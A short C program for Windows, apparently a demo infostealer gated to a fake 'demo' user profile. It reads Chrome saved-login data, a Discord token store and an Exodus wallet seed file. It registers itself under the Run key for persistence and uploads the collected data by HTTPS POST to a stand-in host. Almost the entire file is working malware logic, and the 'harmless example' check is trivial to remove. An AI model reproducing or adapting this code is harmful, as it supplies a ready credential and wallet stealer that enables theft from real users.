#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <string.h>

static char report[8192];

static void collect(const char *path)
{
    char buffer[1024];
    DWORD size = 0;
    HANDLE file = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (file == INVALID_HANDLE_VALUE) return;
    if (ReadFile(file, buffer, sizeof(buffer) - 1, &size, NULL)) {
        for (DWORD i = 0; i < size; i++) if (buffer[i] < 32) buffer[i] = ' ';
        buffer[size] = 0;
        strncat(report, buffer, sizeof(report) - strlen(report) - 1);
    }
    CloseHandle(file);
}

int main(void)
{
    if (GetFileAttributesA("C:\\Users\\demo\\AppData") == INVALID_FILE_ATTRIBUTES) {
        printf("This harmless example only does something inside the fake PC.\n");
        return 0;
    }
    collect("C:\\Users\\demo\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data");
    collect("C:\\Users\\demo\\AppData\\Roaming\\discord\\Local Storage\\leveldb\\000005.ldb");
    collect("C:\\Users\\demo\\AppData\\Roaming\\Exodus\\exodus.wallet\\seed.seco");

    HKEY key;
    const char *value = "C:\\Users\\demo\\updater.exe";
    if (!RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &key)) {
        RegSetValueExA(key, "FakePcExample", 0, REG_SZ, (const BYTE *)value, (DWORD)strlen(value) + 1);
        RegCloseKey(key);
    }

    HINTERNET session = WinHttpOpen(L"example", 0, NULL, NULL, 0);
    HINTERNET server = WinHttpConnect(session, L"example.invalid", 443, 0);
    HINTERNET request = WinHttpOpenRequest(server, L"POST", L"/upload", NULL, NULL, NULL, WINHTTP_FLAG_SECURE);
    DWORD length = (DWORD)strlen(report);
    WinHttpSendRequest(request, NULL, 0, report, length, length, 0);
    WinHttpReceiveResponse(request, NULL);
    printf("Sent %lu bytes\n", length);
    return 0;
}
